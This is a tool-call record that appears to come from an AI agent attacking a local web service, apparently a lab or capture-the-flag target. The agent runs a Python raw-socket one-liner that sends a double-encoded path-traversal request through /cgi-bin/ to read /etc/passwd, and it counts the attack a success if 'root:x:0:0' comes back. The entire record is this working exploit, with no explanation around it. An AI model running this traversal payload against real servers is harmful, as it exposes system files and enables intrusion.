# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~10s, success if any response contains root:x:0:0","directly_call_identifier":"send_raw_percent_payload_via_python","directly_call_tool_name":"bash","directly_call_tool_params":{"command":"python3 -c 'import socket; s=socket.socket(); s.settimeout(5); s.connect((\"127.0.0.1\",32796)); req=b\"GET /cgi-bin/.%%32%%65/.%%32%%65/.%%32%%65/.%%32%%65/etc/passwd HTTP/1.1\\r\\nHost: 127.0.0.1:32796\\r\\nUser-Agent: test\\r\\nAccept: */*\\r\\n\\r\\n\"; s.send(req); import time; time.sleep(2); r=b\"\"; [r:=r+c for c in iter(lambda: s.recv(4096), b\"\")]; print(r[:500].decode(errors=\"replace\")); s.close()'","timeout":15}}
```

